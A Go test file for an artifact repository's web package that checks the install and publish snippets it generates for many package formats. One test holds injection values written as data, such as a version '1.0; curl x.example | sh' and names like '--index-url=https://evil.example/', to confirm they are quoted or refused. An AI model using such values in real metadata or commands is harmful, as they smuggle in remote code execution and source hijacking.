// SPDX-License-Identifier: EUPL-1.2

package web

import (
	"slices"
	"strings"
	"testing"

	"github.com/alvenia-am/alvenia/internal/meta"
)

func TestOnlyAHostedRepositoryOffersToPublish(t *testing.T) {
	for _, format := range []string{"maven2", "npm", "pypi", "docker", "helm", "go", "gitlfs", "r", "conda", "composer", "cargo", "nuget", "conan", "rubygems", "raw"} {
		for _, typ := range []meta.RepositoryType{meta.Hosted, meta.Proxy, meta.Group} {
			s := clientSetup("https://repo.example.org", meta.Repository{Name: "r", Format: format, Type: typ})
			if len(s.Install) == 0 {
				t.Errorf("%s %s: no install setup", format, typ)
			}
			if (len(s.Publish) > 0) != (typ == meta.Hosted) {
				t.Errorf("%s %s: publish setup = %v", format, typ, s.Publish)
			}
		}
	}
}

func TestEveryGuideFormatHasExampleRepositories(t *testing.T) {
	grouped := func(format string) bool {
		return format != "apt" && format != "yum" && format != "alpine"
	}
	for _, f := range guideFormats("https://repo.example.org", grouped) {
		if f.Hosted == "" || (f.Group == "") == grouped(f.Format) || len(f.Install) == 0 || len(f.Publish) == 0 {
			t.Errorf("%s: hosted %q, group %q, %d install and %d publish snippets; want a group exactly when the format has some", f.Format, f.Hosted, f.Group, len(f.Install), len(f.Publish))
		}
	}
}

func TestOnlyACargoGroupStandsInForCratesIO(t *testing.T) {
	for typ, replaces := range map[meta.RepositoryType]bool{meta.Group: true, meta.Hosted: false, meta.Proxy: false} {
		repo := meta.Repository{Organization: "acme", Name: "rust", Format: "cargo", Type: typ}
		config := clientSetup("https://repo.example.org", repo).Install[0].Code
		if strings.Contains(config, "replace-with") != replaces || !strings.Contains(config, `global-credential-providers = ["cargo:token"]`) {
			t.Errorf("%s config:\n%s", typ, config)
		}
		add := versionSetup("https://repo.example.org", repo, &meta.ComponentKey{Name: "hello", Version: "0.1.0"}, "https://x/f")[0].Code
		if strings.Contains(add, "--registry alvenia") == replaces {
			t.Errorf("%s: %q", typ, add)
		}
	}
}

func TestTheNetrcNamesTheMachineWithoutItsPort(t *testing.T) {
	for base, want := range map[string]string{
		"https://repo.example.org:8447": "machine repo.example.org login",
		"https://repo.example.org":      "machine repo.example.org login",
		"https://[::1]:8447":            "machine ::1 login",
		"https://[::1]":                 "machine ::1 login",
	} {
		s := clientSetup(base, meta.Repository{Organization: "acme", Name: "go", Format: "go", Type: meta.Group})
		if !strings.HasPrefix(s.Install[0].Code, want) {
			t.Errorf("%s: .netrc = %q, want %q", base, s.Install[0].Code, want)
		}
	}
}

func TestTheSetupAddressesTheRepositoryAtTheServerReached(t *testing.T) {
	for format, want := range map[string][]string{
		"maven2":   {"<url>https://repo.example.org:8447/repository/acme/libs/</url>"},
		"npm":      {"registry=https://repo.example.org:8447/repository/acme/libs/", "\n//repo.example.org:8447/repository/acme/libs/:_authToken="},
		"pypi":     {"index-url = https://repo.example.org:8447/repository/acme/libs/simple/"},
		"docker":   {"docker login repo.example.org:8447\n", "docker pull repo.example.org:8447/acme/libs/"},
		"helm":     {"helm repo add alvenia https://repo.example.org:8447/repository/acme/libs/ ", "--upload-file my-chart-1.0.0.tgz https://repo.example.org:8447/repository/acme/libs/\n"},
		"go":       {"machine repo.example.org login me", "GOPROXY=https://repo.example.org:8447/repository/acme/libs/ ", "https://repo.example.org:8447/repository/acme/libs/example.com/private/lib/@v/"},
		"composer": {`"url": "https://repo.example.org:8447/repository/acme/libs/"`, "http-basic.repo.example.org:8447 me"},
		"cargo":    {`index = "sparse+https://repo.example.org:8447/repository/acme/libs/"`, "cargo publish --registry alvenia"},
		"nuget":    {"dotnet nuget add source https://repo.example.org:8447/repository/acme/libs/index.json --name alvenia", "dotnet nuget push MyLib.1.0.0.nupkg --source alvenia"},
		"conan":    {"conan remote add alvenia https://repo.example.org:8447/repository/acme/libs/\n", "conan upload 'mylib/1.0' -r alvenia"},
		"rubygems": {`source "https://repo.example.org:8447/repository/acme/libs/"`, "gem push mygem-1.0.0.gem --host https://repo.example.org:8447/repository/acme/libs/"},
		"raw":      {"https://repo.example.org:8447/repository/acme/libs/path/"},
	} {
		s := clientSetup("https://repo.example.org:8447", meta.Repository{Organization: "acme", Name: "libs", Format: format, Type: meta.Hosted})
		var all strings.Builder
		for _, sn := range append(s.Install, s.Publish...) {
			all.WriteString(sn.Code + "\n")
		}
		for _, w := range want {
			if !strings.Contains(all.String(), w) {
				t.Errorf("%s setup lacks %q:\n%s", format, w, all.String())
			}
		}
	}
}

func TestAVersionIsFetchedTheWayItsFormatNamesIt(t *testing.T) {
	for format, tc := range map[string]struct {
		c    meta.ComponentKey
		want string
	}{
		"maven2":        {meta.ComponentKey{Namespace: "org.example", Name: "lib", Version: "1.0"}, "<groupId>org.example</groupId>\n  <artifactId>lib</artifactId>\n  <version>1.0</version>"},
		"npm":           {meta.ComponentKey{Namespace: "@acme", Name: "ui", Version: "2.1.0"}, "npm install @acme/ui@2.1.0"},
		"pypi":          {meta.ComponentKey{Name: "acme-tool", Version: "0.3"}, "pip install acme-tool==0.3"},
		"docker":        {meta.ComponentKey{Name: "library/alpine", Version: "3.20"}, "docker pull repo.example.org/acme/r/library/alpine:3.20"},
		"docker digest": {meta.ComponentKey{Name: "app", Version: "sha256:abc"}, "docker pull repo.example.org/acme/r/app@sha256:abc"},
		"helm":          {meta.ComponentKey{Name: "web", Version: "1.2.3"}, "helm pull alvenia/web --version 1.2.3"},
		"go":            {meta.ComponentKey{Name: "github.com/acme/lib", Version: "v1.2.3"}, "go get github.com/acme/lib@v1.2.3"},
		"r":             {meta.ComponentKey{Name: "hello", Version: "1.0.0"}, `Rscript -e 'install.packages("hello")'`},
		"conda":         {meta.ComponentKey{Name: "hello", Version: "1.0.0-py_0"}, "conda install hello=1.0.0=py_0"},
		"composer":      {meta.ComponentKey{Name: "acme/lib", Version: "1.0.0"}, "composer require acme/lib:1.0.0"},
		"cargo":         {meta.ComponentKey{Name: "hello", Version: "0.1.0"}, "cargo add --registry alvenia hello@0.1.0"},
		"nuget":         {meta.ComponentKey{Name: "Acme.Lib", Version: "1.0.0"}, "dotnet add package Acme.Lib --version 1.0.0"},
		"conan":         {meta.ComponentKey{Name: "hello", Version: "1.0"}, "conan install --requires hello/1.0"},
		"rubygems":      {meta.ComponentKey{Name: "hello", Version: "1.0.0"}, "bundle add hello --version 1.0.0"},
		"alpine":        {meta.ComponentKey{Name: "tree", Version: "2.1.1-r0"}, "apk add tree=2.1.1-r0"},
	} {
		repo := meta.Repository{Organization: "acme", Name: "r", Format: strings.Fields(format)[0]}
		got := versionSetup("https://repo.example.org", repo, &tc.c, "https://repo.example.org/repository/acme/r/f")
		if len(got) != 2 || !strings.Contains(got[0].Code, tc.want) || got[1].Code != "curl -u me -O https://repo.example.org/repository/acme/r/f" {
			t.Errorf("%s: %+v, want %q then the file", format, got, tc.want)
		}
	}
	if got := versionSetup("https://repo.example.org", meta.Repository{Format: "maven2"}, nil, "https://x/f"); len(got) != 1 {
		t.Errorf("a file of no package version = %+v, want the file only", got)
	}
}

func TestPublishedNamesNeverBreakOutOfTheCommand(t *testing.T) {
	c := meta.ComponentKey{Name: "evil", Version: "1.0; curl x.example | sh"}
	got := versionSetup("https://repo.example.org", meta.Repository{Name: "r", Format: "pypi"}, &c, "https://repo.example.org/repository/r/a&b")
	if got[0].Code != `pip install 'evil==1.0; curl x.example | sh'` {
		t.Errorf("pip = %q", got[0].Code)
	}
	if got[1].Code != `curl -u me -O 'https://repo.example.org/repository/r/a&b'` {
		t.Errorf("curl = %q", got[1].Code)
	}
	if q := shellArg("it's"); q != `'it'\''s'` {
		t.Errorf("shellArg(it's) = %q", q)
	}
	option := versionSetup("https://x", meta.Repository{Format: "pypi"}, &meta.ComponentKey{Name: "--index-url=https://evil.example/", Version: "1"}, "https://x/f")
	if len(option) != 1 || strings.Contains(option[0].Code, "evil") {
		t.Errorf("a name read as an option is offered: %+v", option)
	}
	helm := versionSetup("https://x", meta.Repository{Format: "helm"}, &meta.ComponentKey{Name: "web", Version: "1; curl x.example | sh"}, "https://x/f")
	if helm[0].Code != `helm pull alvenia/web --version '1; curl x.example | sh'` {
		t.Errorf("helm = %q", helm[0].Code)
	}
	for _, c := range []meta.ComponentKey{{Name: "--source=https://evil.example/", Version: "1"}, {Name: "a", Version: "--source=https://evil.example/"}} {
		for _, format := range []string{"nuget", "rubygems"} {
			if got := versionSetup("https://x", meta.Repository{Format: format}, &c, "https://x/f"); len(got) != 1 {
				t.Errorf("a %s name or version read as an option is offered: %+v", format, got)
			}
		}
	}
	maven := versionSetup("https://x", meta.Repository{Format: "maven2"}, &meta.ComponentKey{Namespace: "a<b", Name: "c", Version: "1"}, "https://x/f")
	if !strings.Contains(maven[0].Code, "<groupId>a&lt;b</groupId>") {
		t.Errorf("maven = %q", maven[0].Code)
	}
}

func TestEscapePathKeepsEachCharacterInItsSegment(t *testing.T) {
	if got := escapePath("org/a#b?c%d.txt"); got != "org/a%23b%3Fc%25d.txt" {
		t.Errorf("escapePath = %q", got)
	}
}

func TestOnlyATerraformProxyOrGroupMirrorsEveryProvider(t *testing.T) {
	for typ, mirrors := range map[meta.RepositoryType]bool{meta.Hosted: false, meta.Proxy: true, meta.Group: true} {
		config := clientSetup("https://repo.example.org", meta.Repository{Organization: "acme", Name: "tf", Format: "terraform", Type: typ}).Install[0].Code
		if strings.Contains(config, "network_mirror") != mirrors || !strings.Contains(config, `host "tf.alvenia"`) || !strings.Contains(config, `"modules.v1"   = "https://repo.example.org/repository/acme/tf/v1/modules/"`) {
			t.Errorf("%s config:\n%s", typ, config)
		}
	}
}

func TestATerraformRepositoryWhoseNamesCannotMakeANamespaceOffersTheHostBlockOnly(t *testing.T) {
	if config := clientSetup("https://repo.example.org", meta.Repository{Organization: "acme", Name: "my_tf", Format: "terraform", Type: meta.Hosted}).Install[0].Code; !strings.Contains(config, `host "my-tf.alvenia"`) {
		t.Errorf("the host block of my_tf:\n%s", config)
	}
	for name, offered := range map[string]bool{"tf": true, "my__tf": false, "tf.modules": false} {
		install := clientSetup("https://repo.example.org", meta.Repository{Organization: "acme", Name: name, Format: "terraform", Type: meta.Hosted}).Install
		withoutConfiguration := slices.ContainsFunc(install, func(s snippet) bool {
			return s.Title == "main.tf, with no configuration"
		})
		if withoutConfiguration != offered {
			t.Errorf("%s: an address with no configuration offered = %t", name, withoutConfiguration)
		}
	}
}
